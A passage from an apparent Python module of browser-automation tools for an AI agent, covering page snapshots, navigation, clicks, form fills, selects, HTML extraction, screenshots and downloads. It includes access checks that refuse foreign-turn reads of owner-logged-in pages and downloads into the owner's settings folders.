            pass   # a label IDNA refuses: kept as it is, the same on both sides of a comparison
        if ":" in host:
            host = f"[{host}]"
        port = parts.port
        shown = "" if port is None or port == _DEFAULT_PORTS.get(scheme) else f":{port}"
        return f"{scheme}://{host}{shown}"
    except Exception:
        return None


_WEB_SCHEMES = ("http", "https")
NON_WEB_DESTINATION = "destination unknown (data/blob/script URL)"


def _web_origin_of(url: Any) -> Optional[str]:
    """`_origin_of` for an http(s) URL only: None for data:, blob:, javascript:, file:,
    about: and anything unreadable. A foreign turn's page on such an address counts as off
    the approved origin, and the card does not call it the same origin or another one
    (Zcode #191 P4). Fails closed."""
    origin = _origin_of(url)
    return origin if origin and origin.split("://", 1)[0] in _WEB_SCHEMES else None


def _where_now(url: Any) -> str:
    """How a refusal names where the page is: its http(s) origin, or what kind of address."""
    origin = _web_origin_of(url)
    if origin:
        return origin
    try:
        scheme = (_urlparse(str(url or "").strip()).scheme or "").lower()
    except Exception:
        scheme = ""
    return f"a non-web address ({scheme}:)" if scheme else "an address that could not be read"


def _write_marks(session: Any, **marks: Any) -> bool:
    """Write the per-navigation marks on a session. A session that cannot carry attributes
    must not break a browse: the write is logged and skipped, and a page with no mark is read
    as the owner's (`_owner_page_refusal` defaults to it), so a foreign turn is refused and the
    owner still reads it. Fails closed."""
    try:
        for name, value in marks.items():
            setattr(session, name, value)
        return True
    except Exception as e:
        log.warning("browser marks could not be written (%s: %s); the page counts as the "
                    "owner's", type(e).__name__, e)
        return False


def _note_turn_of_binding(session: Any, ctx: ToolContext, page_url: Any = None) -> None:
    """Record which turn last opened the page this session shows (browse_page keep_open,
    browser_navigate), per navigation (Zcode #176): the owner's own turn, or one named
    foreign turn. A foreign turn's opening was approved by the owner for that turn only, so
    its page may be read on that turn and on no later one; the owner's next opening resets
    the mark. When the asker cannot be told, the page counts as the owner's (fail closed).

    `page_url` is where the page is now: its origin is the one the owner's approval covered
    (Zcode #184 P3), and a foreign action that leaves it needs a fresh approval. A fresh
    opening, or the owner's own action, also clears a "moved off" mark."""
    from ..owner_approval import asker_is_owner
    try:
        on_owner_turn = bool(asker_is_owner(ctx))
    except Exception:
        on_owner_turn = True
    _write_marks(
        session,
        _bound_on_owner_turn=on_owner_turn,
        _bound_turn_token=None if on_owner_turn else _turn_token(ctx),
        _approved_origin=_web_origin_of(page_url),
        _moved_to_origin=None,
    )


def _reevaluate_mark_after_action(session: Any, ctx: ToolContext, page_url: Any) -> None:
    """Re-read the per-navigation mark after an action that may have moved the page
    (click, fill, select, download, switch_tab; Zcode #184 P3).

    The owner's own action makes the page the owner's again. A foreign turn's action that
    left the page on an origin other than the one the owner approved, or on one that cannot
    be told (fail closed), marks the page: it is not read on a foreign turn until
    browser_navigate opens it again and the owner is asked."""
    from ..owner_approval import asker_is_owner
    try:
        on_owner_turn = bool(asker_is_owner(ctx))
    except Exception:
        on_owner_turn = False
    if on_owner_turn:
        _note_turn_of_binding(session, ctx, page_url)
        return
    now = _web_origin_of(page_url)
    approved = getattr(session, "_approved_origin", None)
    if now is None or approved is None or now != approved:
        _write_marks(session, _moved_to_origin=_where_now(page_url))


async def _read_page_url(session: Any) -> Optional[str]:
    """Where the session's page is now, or None when it cannot be asked."""
    try:
        url = await _run_in_session(session, "page_url", _touch=False, _timeout=5)
    except Exception as e:
        log.debug("page url unavailable: %s", e)
        return None
    return url if isinstance(url, str) and url else None


async def _settle_after_action(session: Any) -> None:
    """The session's bounded settle wait (`settle_after_action`); a session that has none, or
    a wait that fails, is skipped: the reads re-check the address anyway."""
    try:
        await _run_in_session(session, "settle_after_action", _touch=False,
                              _timeout=_ACTION_SETTLE_TIMEOUT_MS / 1000 + 2)
    except Exception as e:
        log.debug("settle after an action skipped: %s", e)


def _reevaluates_mark(handler):
    """Decorator for the browser actions that can move the page: after the action, whatever
    its answer, the page is given a bounded wait to settle (a click returns before the
    navigation it started commits) and the per-navigation mark is re-read against where the
    page is now."""
    @functools.wraps(handler)
    async def wrapper(ctx, *args, **kwargs):
        try:
            return await handler(ctx, *args, **kwargs)
        finally:
            try:
                session = _active_browser_sessions.get(ctx.agent_root.name)
                if session is not None:
                    await _settle_after_action(session)
                    _reevaluate_mark_after_action(session, ctx, await _read_page_url(session))
            except Exception as e:
                log.warning("browser mark could not be re-read after an action: %s", e)
    return wrapper


def _room_login_refusal(ctx: ToolContext, tool: str, session: Any = None) -> Optional[str]:
    """Why a tool may not act under the owner's login in this room, or None (ADR-049
    Decision 9): in a group where a node that is not one of the owner's is present, a window
    logged in as the owner (a scoped, not anonymous session) is neither read nor driven,
    whoever asked and whatever the chat's audience mark says. `session` None means the call
    itself would log in (browse_page with use_auth)."""
    if session is not None and (not getattr(session, "_etld1s", None)
                                or getattr(session, "_anonymous", False)):
        return None
    from ..owner_approval import is_multi_node_group
    if not is_multi_node_group(ctx):
        return None
    log.info("%s refused: a node that is not the owner's is in this room, and the page is "
             "logged in as the owner", tool)
    return (f"⚠️ {tool} was not run: another person's node is in this chat, and nothing logged "
            f"in as the owner is used here, whoever asks. Use it in a chat of the owner's own.")


def _owner_page_refusal(ctx: ToolContext, session: Any, tool: str) -> Optional[str]:
    """Why a read-only tool may not read this page for this turn's asker, or None (Zcode #154).

    A window kept open under the owner's login (a scoped, not anonymous session) whose page
    was last opened on the owner's own turn is not read on a turn someone else asked for:
    the read-only browser tools ask nobody (Mike's answer to Q3, #138). A session with no
    record of the turn that opened it counts as the owner's (fail closed). A page a foreign
    turn opened is read on that same turn only: a later foreign turn did not get the owner's
    approval for it (Zcode #176)."""
    if not getattr(session, "_etld1s", None) or getattr(session, "_anonymous", False):
        return None
    room = _room_login_refusal(ctx, tool, session)
    if room:
        return room
    from ..owner_approval import asker_is_owner, turn_asker
    if asker_is_owner(ctx):
        return None
    moved = getattr(session, "_moved_to_origin", None)
    if moved:
        who = turn_asker(ctx).label()
        log.info("%s refused for %s: the page moved to %s after the owner's approval",
                 tool, who, moved)
        return (f"⚠️ {tool} was not run: an action moved the open page to {moved}, which is "
                f"not the address the owner approved, and the page is logged in as the owner. "
                f"Open the page you mean with browser_navigate, which asks the owner.")
    bound_token = getattr(session, "_bound_turn_token", None)
    if getattr(session, "_bound_on_owner_turn", True) is False:
        if bound_token is not None and bound_token == getattr(ctx, "_browser_turn_token", None):
            return None
        who = turn_asker(ctx).label()
        log.info("%s refused for %s: the page was opened logged in as the owner on an earlier "
                 "turn", tool, who)
        return (f"⚠️ {tool} was not run: the open page was opened logged in as the owner on "
                f"an earlier turn, and the owner's approval covered that turn only. Open it "
                f"again with browser_navigate, which asks the owner.")
    who = turn_asker(ctx).label()
    log.info("%s refused for %s: the page was opened logged in as the owner on his own turn",
             tool, who)
    return (f"⚠️ {tool} was not run: the open page was opened logged in as the owner on the "
            f"owner's own turn, and {who}, who asked for this turn, is not the owner.")


def _needs_origin_check(ctx: ToolContext, session: Any) -> bool:
    """A read on a foreign turn of a page logged in as the owner: the page's address is
    compared with the approved origin on every read."""
    if not getattr(session, "_etld1s", None) or getattr(session, "_anonymous", False):
        return False
    from ..owner_approval import asker_is_owner
    try:
        return not asker_is_owner(ctx)
    except Exception:
        return True


def _origin_drift_refusal(ctx: ToolContext, session: Any, tool: str, page_url: Any) -> Optional[str]:
    """None when the page is on exactly the origin the owner approved (scheme, host and
    port); else the refusal, and the page is marked moved for later reads too. An address
    that cannot be read, or one that is not http(s), is off the origin (fail closed)."""
    now = _web_origin_of(page_url)
    approved = getattr(session, "_approved_origin", None)
    if now is not None and approved is not None and now == approved:
        return None
    where = _where_now(page_url)
    _write_marks(session, _moved_to_origin=where)
    from ..owner_approval import turn_asker
    log.info("%s refused for %s: the page is at %s, not the approved origin %s",
             tool, turn_asker(ctx).label(), where, approved)
    return (f"⚠️ {tool} was not run: the open page is now at {where}, not "
            f"{approved or 'an origin'} the owner approved, and the page is logged in as the "
            f"owner. Open the page you mean with browser_navigate, which asks the owner.")


async def _owner_page_read_refusal(ctx: ToolContext, session: Any, tool: str) -> Optional[str]:
    """`_owner_page_refusal`, then, for a foreign turn's read of a page it may read, the
    page's address now against the approved origin (Zcode #191 P3). The mark set after an
    action is read once, and a late navigation (a click that committed after the action
    returned, a JS or meta redirect after browser_navigate, a move to another subdomain the
    route gate lets through) would otherwise go unseen. A reader calls this before and after
    it reads, so a navigation that commits during the read drops what was read."""
    refusal = _owner_page_refusal(ctx, session, tool)
    if refusal or not _needs_origin_check(ctx, session):
        return refusal
    return _origin_drift_refusal(ctx, session, tool, await _read_page_url(session))


def _format_scrollable_hints(containers: list[dict]) -> str:
    """Format detected scrollable containers as CSS hints for the agent."""
    if not containers:
        return ""
    lines = ["\n\n📋 Scrollable containers detected (use with browser_collect):"]
    for c in containers:
        item_hint = ""
        if c.get("itemSelector"):
            item_hint = f", items: \"{c['itemSelector']}\""
        lines.append(
            f"  • \"{c['container']}\" ({c.get('itemCount', '?')} children{item_hint})"
        )
    return "\n".join(lines)


@_reports_late_results
async def browser_snapshot(ctx: ToolContext, raw: bool = False) -> str:
    """Return the current page's accessibility-tree snapshot tagged
    with @eN ref ids. Routes oversized snapshots through the per-agent
    summarization config (LLM if configured, else line truncate).
    When raw=True, skip summarization and return the full tree."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    refusal = await _owner_page_read_refusal(ctx, session, "browser_snapshot")
    if refusal:
        return refusal
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            tree, _refs = await _run_in_session(session, "a11y_snapshot")
        except Exception as e:
            log.warning(
                "snapshot failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Snapshot failed: {type(e).__name__}: {e}"
        try:
            containers = await _run_in_session(
                session, "detect_scrollable_containers",
            )
        except Exception:
            containers = []
    late = await _owner_page_read_refusal(ctx, session, "browser_snapshot")
    if late:
        return late
    css_hints = _format_scrollable_hints(containers)
    if raw:
        return tree + css_hints
    summarized = await _maybe_summarize_snapshot(tree, ctx, agent_id)
    return summarized + css_hints


@_reports_late_results
async def browser_navigate(ctx: ToolContext, url: str) -> str:
    """Navigate the active browser session to URL within the auth
    domains. Returns the post-navigation accessibility snapshot,
    prefixed with the HTTP status when the server answered 4xx/5xx —
    a 404 renders as an ordinary page, so without this the agent
    cannot tell a missing page from a real one and waits out full
    click timeouts on elements that were never there."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_navigate", session)
    if room:
        return room
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            snapshot = await _run_in_session(session, "navigate", url)
        except ValueError as e:
            return f"⚠️ Domain blocked: {e}"
        except Exception as e:
            log.warning(
                "navigate failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Navigate failed: {type(e).__name__}: {e}"
        _note_turn_of_binding(session, ctx, await _read_page_url(session))
    status_note = ""
    if snapshot.startswith(HTTP_ERROR_PREFIX):
        head, _, snapshot = snapshot.partition("\n\n")
        status_note = f"{head}\n\n"
    summarized = await _maybe_summarize_snapshot(snapshot, ctx, agent_id)
    if summarized:
        return f"Navigated to {url}\n\n{status_note}{summarized}"
    if status_note:
        return f"Navigated to {url}\n\n{status_note.strip()}"
    return f"Navigated to {url}"


def _format_scroll_result(info: Any, direction: str, amount: int) -> str:
    text = _format_scroll_measurement(info, direction, amount)
    if isinstance(info, dict) and info.get("starved") is True:
        text += f"\n{_scroll_not_repainting_note(info.get('raf'))}. Restore the window on screen for the wheel step."
    return text


def _format_scroll_measurement(info: Any, direction: str, amount: int) -> str:
    """The agent's answer to a scroll: what moved, on which element, and
    whether the edge was reached. The requested amount is never reported
    as the movement (Ark was told «Scrolled down by 1200px» eight times
    while the page sat at its end, 2026-10-04)."""
    try:
        before = info["before"]
        after = info["after"]
        height = info["height"]
        client = info["client"]
        target = info.get("target") or "the page"
        if None in (before, after, height, client):
            raise KeyError("incomplete")
        moved = abs(after - before)
        max_top = max(height - client, 0)
    except (TypeError, KeyError, AttributeError):
        return (
            f"Scrolled {direction} (requested {amount}px), but the position "
            f"could not be measured, so how far the page moved is unknown."
        )
    if direction == "up":
        at_edge, edge = after <= 1, "top"
    else:
        at_edge, edge = after >= max_top - 1, "bottom"
    pos = f"scrollTop {after:g} of {max_top:g}"
    if moved < 1:
        if at_edge:
            return (
                f"Did not move: already at the {edge} of {target} ({pos}). "
                f"Further scrolling {direction} will not move this element."
            )
        return (
            f"Did not move: {target} did not scroll {direction} although it "
            f"is not at its {edge} ({pos}). Something else may be capturing "
            f"the scroll; try another position or element."
        )
    text = (
        f"Scrolled {direction} {moved:g} of {amount} px (target: {target}; "
        f"scrollTop {before:g} -> {after:g} of {max_top:g})"
    )
    if at_edge:
        text += (
            f"; reached the {edge} - further scrolling {direction} will not "
            f"move this element"
        )
    return text


@_reports_late_results
async def browser_scroll(
    ctx: ToolContext, direction: str = "down", amount: int = 500,
) -> str:
    """Scroll the active page up or down by a pixel amount."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_scroll", session)
    if room:
        return room
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            info = await _run_in_session(
                session, "scroll", direction, amount,
            )
        except Exception as e:
            log.warning(
                "scroll failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Scroll failed: {type(e).__name__}: {e}"
    return _format_scroll_result(info, direction, amount)


@_reports_late_results
@_reevaluates_mark
async def browser_click(
    ctx: ToolContext, ref_or_selector: str, timeout: int = 30000,
) -> str:
    """Click an element by @eN ref (from last snapshot) or CSS selector."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_click", session)
    if room:
        return room
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            outcome = await _run_in_session(
                session, "click", ref_or_selector, timeout,
            )
        except ValueError as e:
            return f"⚠️ {e}"
        except Exception as e:
            log.warning(
                "click failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            # First line only: Playwright appends a call log dozens of lines
            # long, and what the agent needs after it is the probes.
            diagnosis = getattr(e, _CLICK_DIAGNOSIS_ATTR, None) or {}
            lines = [
                f"⚠️ Click failed: {type(e).__name__}: "
                f"{_one_line(str(e).split(chr(10))[0])}"
            ]
            if diagnosis.get("starved"):
                lines.append(_WINDOW_NOT_PAINTED)
            asked = diagnosis.get("asked_ms")
            waited = diagnosis.get("waited_ms")
            if asked and waited and waited < asked:
                lines.append(
                    f"The wait was cut to {waited // 1000}s (asked "
                    f"{asked // 1000}s) so that this answer arrives inside "
                    f"the {_CLICK_TOOL_TIMEOUT_SEC}s tool limit."
                )
            if diagnosis.get("call_log"):
                lines.append(
                    "The browser engine's log of the wait: "
                    f"{_one_line(diagnosis['call_log'], 700)}"
                )
            lines.extend(_probe_answer_lines(diagnosis.get("probes")))
            return "\n".join(lines)
    if isinstance(outcome, dict) and outcome.get("delivery") == _CLICK_DELIVERY_EVENT:
        return (
            f"Clicked {ref_or_selector} (as a DOM event; window not painted).\n"
            f"{_WINDOW_NOT_PAINTED}"
        )
    return f"Clicked {ref_or_selector}"


@_reports_late_results
@_reevaluates_mark
async def browser_fill(
    ctx: ToolContext, ref_or_selector: str, text: str,
) -> str:
    """Fill an input element by @eN ref or CSS selector with text."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_fill", session)
    if room:
        return room
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            await _run_in_session(session, "fill", ref_or_selector, text)
        except ValueError as e:
            return f"⚠️ {e}"
        except Exception as e:
            log.warning(
                "fill failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            diagnosis = getattr(e, _FILL_DIAGNOSIS_ATTR, None) or {}
            lines = [
                f"⚠️ Fill failed: {type(e).__name__}: "
                f"{_one_line(str(e).split(chr(10))[0])}"
            ]
            waited = diagnosis.get("waited_ms")
            if waited:
                lines.append(
                    f"The wait was cut to {waited // 1000}s so that this "
                    f"answer arrives inside the {_FILL_TOOL_TIMEOUT_SEC}s "
                    f"tool limit."
                )
            if diagnosis.get("call_log"):
                lines.append(
                    "The browser engine's log of the wait: "
                    f"{_one_line(diagnosis['call_log'], 700)}"
                )
            return chr(10).join(lines)
    return f"Filled {ref_or_selector} ({len(text)} chars)"


def _select_url_sentence(result: dict) -> str:
    if result.get("navigated"):
        return f"The page URL changed to {_one_line(result.get('url_after') or '')}."
    return "The page URL did not change."


def _select_option_list(result: dict) -> str:
    """The options an ordinary select holds, so a misread label costs one
    call and not a second snapshot. Never reached for a withheld select —
    its options are not in `result` at all."""
    options = result.get("options") or []
    shown = [
        f'"{_one_line(str(o.get("label") or ""), _SELECT_OPTION_LIMIT)}"'
        f' (value "{_one_line(str(o.get("value") or ""), _SELECT_OPTION_LIMIT)}")'
        + (", disabled" if o.get("disabled") else "")
        for o in options[:_SELECT_OPTIONS_SHOWN]
    ]
    more = len(options) - len(shown)
    tail = f", and {more} more" if more > 0 else ""
    return "; ".join(shown) + tail


def _select_answer(ref: str, result: dict) -> str:
    """What was selected and whether the page moved — and for a select the
    snapshot withholds, neither the option nor its siblings."""
    status = (result or {}).get("status")
    secret = bool((result or {}).get("secret"))
    if status == "not_a_select":
        tag = result.get("tag") or "unknown element"
        return (
            f"⚠️ {ref} is a <{tag}>, not a <select>, and nothing was changed. "
            f"browser_select drives native selects only — browser_fill types "
            f"into a text field, browser_click presses a button or a link and "
            f"opens a dropdown built from divs."
        )
    if status == "select_disabled":
        return f"⚠️ The select {ref} is disabled; nothing was changed."
    if status == "multiple":
        return (
            f"⚠️ {ref} is a <select multiple>; nothing was changed. "
            f"browser_select sets one option and does not drive multi-selects."
        )
    if status == "option_disabled":
        return (
            f'⚠️ The option "{_one_line(result.get("label") or "", _SELECT_OPTION_LIMIT)}"'
            f' (value "{_one_line(result.get("value") or "", _SELECT_OPTION_LIMIT)}")'
            f" in {ref} is disabled; nothing was changed."
        )
    if status == "no_such_option":
        if secret:
            return (
                f"⚠️ Nothing was selected: {ref} has no enabled option "
                f"matching what you named. This select is a secret field, so "
                f"its options are not listed here; it has "
                f"{result.get('option_count', 0)} of them."
            )
        return (
            f"⚠️ Nothing was selected: {ref} has no option whose "
            f"{result.get('by')} is "
            f'"{_one_line(str(result.get("named")), _SELECT_OPTION_LIMIT)}". '
            f"Its options are: {_select_option_list(result)}."
        )
    if status == "failed":
        return (
            f"⚠️ Nothing was selected: "
            f"{_one_line(result.get('reason') or 'unknown')}"
        )
    if secret:
        return (
            f"Selected the option you named in {ref}. This select is a secret "
            f"field, so its label, its value and its other options are "
            f"withheld. {_select_url_sentence(result)}"
        )
    label = _one_line(result.get("label") or "", _SELECT_OPTION_LIMIT)
    value = _one_line(result.get("value") or "", _SELECT_OPTION_LIMIT)
    named = f'"{label}" (value "{value}")' if label else f'value "{value}"'
    return f"Selected {named} in {ref}. {_select_url_sentence(result)}"


@_reports_late_results
@_reevaluates_mark
async def browser_select(
    ctx: ToolContext,
    ref_or_selector: str,
    value: Optional[str] = None,
    label: Optional[str] = None,
    index: Optional[int] = None,
) -> str:
    """Choose one option of a native <select> by its value, its visible label
    or its 0-based index. Answers with the option now selected and whether the
    page URL changed; it does not submit the form."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_select", session)
    if room:
        return room
    named_by = {"value": value, "label": label, "index": index}
    given = [name for name in _SELECT_CRITERIA if named_by[name] is not None]
    if len(given) != 1:
        return (
            "⚠️ Give exactly one of value, label or index — "
            + ("none was given" if not given else f"{' and '.join(given)} were given")
            + ". value is the option's value attribute, label its visible "
            "text, index its 0-based position among all the options."
        )
    by = given[0]
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            result = await _run_in_session(
                session, "select", ref_or_selector, by, named_by[by],
            )
        except ValueError as e:
            return f"⚠️ {e}"
        except Exception as e:
            log.warning(
                "select failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Select failed: {type(e).__name__}: {e}"
    return _select_answer(ref_or_selector, result)


@_reports_late_results
async def browser_wait_for(
    ctx: ToolContext, ref_or_selector: str, timeout: int = 30000,
) -> str:
    """Wait for an element by @eN ref or CSS selector to become visible."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    room = _room_login_refusal(ctx, "browser_wait_for", session)
    if room:
        return room
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            await _run_in_session(
                session, "wait_for", ref_or_selector, timeout,
            )
        except ValueError as e:
            return f"⚠️ {e}"
        except Exception as e:
            log.warning(
                "wait failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Wait failed: {type(e).__name__}: {e}"
    return f"Element {ref_or_selector} is visible"


@_reports_late_results
async def browser_extract(ctx: ToolContext, save_to: Optional[str] = None) -> str:
    """Return the current page's full HTML (fallback inspection
    surface when the accessibility tree is insufficient)."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    refusal = await _owner_page_read_refusal(ctx, session, "browser_extract")
    if refusal:
        return refusal
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            html = await _run_in_session(session, "extract")
        except Exception as e:
            log.warning(
                "extract failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Extract failed: {type(e).__name__}: {e}"
    late = await _owner_page_read_refusal(ctx, session, "browser_extract")
    if late:
        return late
    saved_to, save_warning = _save_page_markdown(ctx, save_to, html)
    return f"{_extract_header(len(html), saved_to, save_warning)}\n\n{html}"


def _extract_header(
    total: int, saved_to: Optional[str], save_warning: Optional[str],
) -> str:
    """Say how much HTML this is, and where the rest of it went.

    Raw HTML is the largest thing any of these tools returns and it went back
    with no size and no continuation at all, so a page of half a million
    characters arrived as fifteen thousand with nothing to say the difference.
    """
    from ..loop import TOOL_RESULT_CHAR_CAP

    parts = [f"[browser_extract | {total} chars of HTML"]
    if save_warning:
        parts.append(save_warning)
    if saved_to:
        parts.append(
            f"saved: all {total} chars written to {saved_to} — read it with"
            f" read_file(path, offset=, limit=)"
        )
    elif total > TOOL_RESULT_CHAR_CAP:
        parts.append(
            f"a tool result is cut at {TOOL_RESULT_CHAR_CAP} chars before it reaches"
            f" you — pass save_to='page.html' to keep the rest"
        )
    return " | ".join(parts) + "]"


@_reports_late_results
async def browser_screenshot(
    ctx: ToolContext, full_page: bool = False,
) -> str:
    """Capture a screenshot of the active page. Saves PNG under the
    agent's screenshots/ directory with an LRU cap of 50 files."""
    agent_id = ctx.agent_root.name
    session = _get_session_or_error(agent_id)
    if session is None:
        return _NO_SESSION_MSG
    refusal = await _owner_page_read_refusal(ctx, session, "browser_screenshot")
    if refusal:
        return refusal
    screenshots_dir = ctx.agent_root / "screenshots"
    screenshots_dir.mkdir(parents=True, exist_ok=True)
    ts = datetime.now(timezone.utc).strftime("%Y%m%dT%H%M%SZ")
    path = screenshots_dir / f"{ts}.png"
    lock = _get_session_lock(agent_id)
    async with lock:
        try:
            await _run_in_session(
                session, "screenshot", full_page, str(path),
            )
        except Exception as e:
            log.warning(
                "screenshot failed (agent=%s): %s: %s",
                agent_id, type(e).__name__, str(e).split(chr(10))[0],
            )
            return f"⚠️ Screenshot failed: {type(e).__name__}: {e}"
    late = await _owner_page_read_refusal(ctx, session, "browser_screenshot")
    if late:
        try:
            path.unlink(missing_ok=True)  # what the moved page showed is not kept either
        except OSError:
            pass
        return late
    try:
        _cleanup_screenshots_lru(screenshots_dir, max_keep=50)
    except Exception:
        pass
    try:
        rel = path.relative_to(ctx.agent_root)
        return f"Saved screenshot to {rel}"
    except ValueError:
        return f"Saved screenshot to {path}"


_DOWNLOAD_DIR_DEFAULT = "downloads"
_DOWNLOAD_NOTE_LIMIT = 300


def _resolve_download_dir(ctx: ToolContext, directory: str) -> Path:
    """Where a download may land: the resolver every other file tool uses, so
    a grant and a refusal read the same here as there."""
    from .core import _resolve_file_path

    target = _resolve_file_path(
        ctx, directory or _DOWNLOAD_DIR_DEFAULT, require_write=True,
    )
    # A download names its own file, so the folder is judged instead: the DPC home itself
    # and a chat's folder under conversations/ hold the owner's settings files (Anti #127).
    from .core import _dpc_home
    import os
    try:
        home = _dpc_home().resolve()
        resolved = target.resolve()
        owners = (os.path.normcase(str(resolved)) == os.path.normcase(str(home))
                  or os.path.normcase(str(resolved.parent)) == os.path.normcase(str(home / "conversations")))
    except (OSError, ValueError):
        owners = False
    if owners:
        raise PermissionError(f"{resolved} holds the owner's settings; downloads go elsewhere")
    if target.exists() and not target.is_dir():
        raise NotADirectoryError(f"{directory!r} is a file, not a directory")
    target.mkdir(parents=True, exist_ok=True)
    return target


def _append_download_record(directory: Path, record: dict) -> Optional[str]:
    """One JSON line per saved file, in the directory the files are in.

    Beside the files rather than in the agent's state, so a folder copied
    elsewhere still says where each file came from. Returns None, or the
    reason the line was not written — a ledger that failed must not cost the
    file it describes.
    """
    try:
        with open(
            directory / DOWNLOAD_LEDGER_NAME, "a", encoding="utf-8",
        ) as fh:
            fh.write(json.dumps(record, ensure_ascii=False) + "\n")
        return None
    except Exception as exc:
        log.warning("download ledger write failed in %s: %s", directory, exc)
        return f"{type(exc).__name__}: {exc}"


def _download_ledger_tally(directory: Path) -> Tuple[int, int]:
    """(records, records dated today in UTC). Some sites meter downloads and
    charge for each, and that charge cannot be given back, so the count is
    part of the answer rather than something to go and look up."""
    total = 0
    today_count = 0
    today = datetime.now(timezone.utc).strftime("%Y-%m-%d")
    try:
        text = (directory / DOWNLOAD_LEDGER_NAME).read_text(encoding="utf-8")
    except OSError:
        return 0, 0
    for line in text.splitlines():
        if not line.strip():
            continue
        total += 1
        try:
            saved_at = json.loads(line).get("saved_at", "")
        except ValueError:
            continue
        if str(saved_at).startswith(today):
            today_count += 1
    return total, today_count


def _probe_answer_lines(probes: Optional[List[str]]) -> List[str]:
    """The probe outcomes, one per line, under a heading that says js_click
    acted.

    That last probe is also a press that got through, so an agent reading
    "js_click: passed" must not be left thinking the page stood still."""
    if not probes:
        return []
    return [
        "The click never reached the page; js_click below is also an "
        "attempt, so a pass there may have acted on it:"
    ] + [f"  {line}" for line in probes]


def _download_answer(
    ctx: ToolContext, directory: Path, result: dict, note: str,
) -> str:
    """The saved file stated as what it is, then where it came from, then
    what the ledger in that directory now holds."""
    status = (result or {}).get("status")
    if status == "no_download":
        waited = int((result.get("timeout_ms") or 0) / 1000)
        before = _one_line(result.get("url_before") or "<unknown>")
        now = _one_line(result.get("page_url") or "<unknown>")
        tabs = int(result.get("tab_count") or 0)
        # Facts only. The sentence that used to stand here guessed the element
        # was an ordinary link; on the live run the button was the right one
        # and the network was down, so the guess cost a turn.
        moved = before != now
        lines = [
            f"No download started within {waited}s of the click "
            f"({result.get('error', 'TimeoutError')}).",
            f"The page was {before} before the click and is {now} now — "
            f"{'the URL changed' if moved else 'the URL did not change'}.",
            f"The browser context has {tabs} tab(s).",
        ]
        # What to do next, from the one fact that separates the two cases.
        lines.append(
            "The page advanced: take a fresh browser_snapshot and run "
            "browser_download on the link the new page offers."
            if moved else
            "The page did not move: a fresh browser_snapshot and the same "
            "click again is the move that has worked here."
        )
        if result.get("window_not_painted"):
            lines.append(_WINDOW_NOT_PAINTED)
        lines.extend(_probe_answer_lines(result.get("probes")))
        # What the page itself offers off its own host — a site's own fallback
        # link is the usual answer to a button that starts nothing. A page
        # that could not be asked (None) says nothing rather than claiming it
        # carries none.
        links = result.get("cross_host_links")
        if links:
            named = "; ".join(
                f'"{link.get("text") or ""}" -> {link.get("href") or ""}'
                for link in links
            )
            lines.append(f"Links on this page to other hosts: {named}")
        elif links is not None:
            lines.append("This page has no links to other hosts.")
        lines.append(
            "timeout_seconds bounds the wait for a download to START, not the "
            "transfer that follows: raising it helps only when the site is "
            "slow to begin one."
        )
        return "\n".join(lines)
    if status == "too_large":
        return (
            f"⚠️ Refused: the file is {result['size']:,} bytes, over the "
            f"{result['max_bytes']:,}-byte cap. Nothing was saved and nothing "
            f"was recorded."
        )
    if status == "failed":
        return (
            f"⚠️ The download did not finish: "
            f"{_one_line(result.get('reason') or 'unknown')}. Nothing was "
            f"saved and nothing was recorded."
        )

    path = Path(result["path"])
    try:
        shown = path.relative_to(ctx.agent_root).as_posix()
    except ValueError:
        shown = str(path)
    detected = result.get("detected_type", "unknown")

    lines: List[str] = []
    if result.get("type_mismatch"):
        # First line, because the model plans on this: a login page under a
        # `.pdf` name is not the file that was asked for.
        claimed = path.suffix.lstrip(".") or "no extension"
        if detected == "html":
            lines.append(
                f"⚠️ This is an HTML page, not a file — the bytes say html, "
                f"the name says .{claimed}. Kept as evidence at {shown}; do "
                f"not count it as what you asked for."
            )
        else:
            lines.append(
                f"⚠️ The bytes say {detected}, the name says .{claimed} — kept "
                f"at {shown}, but it is not what its name claims."
            )
    lines.append(
        f"Saved {shown} — {detected}, {result['size']:,} bytes, "
        f"sha256 {result['sha256']}"
    )
    lines.append(
        f'The site suggested the name "{_one_line(result.get("suggested") or "")}"'
    )
    if result.get("source_url"):
        lines.append(f"It came from {_one_line(result['source_url'])}")
    if result.get("started_by"):
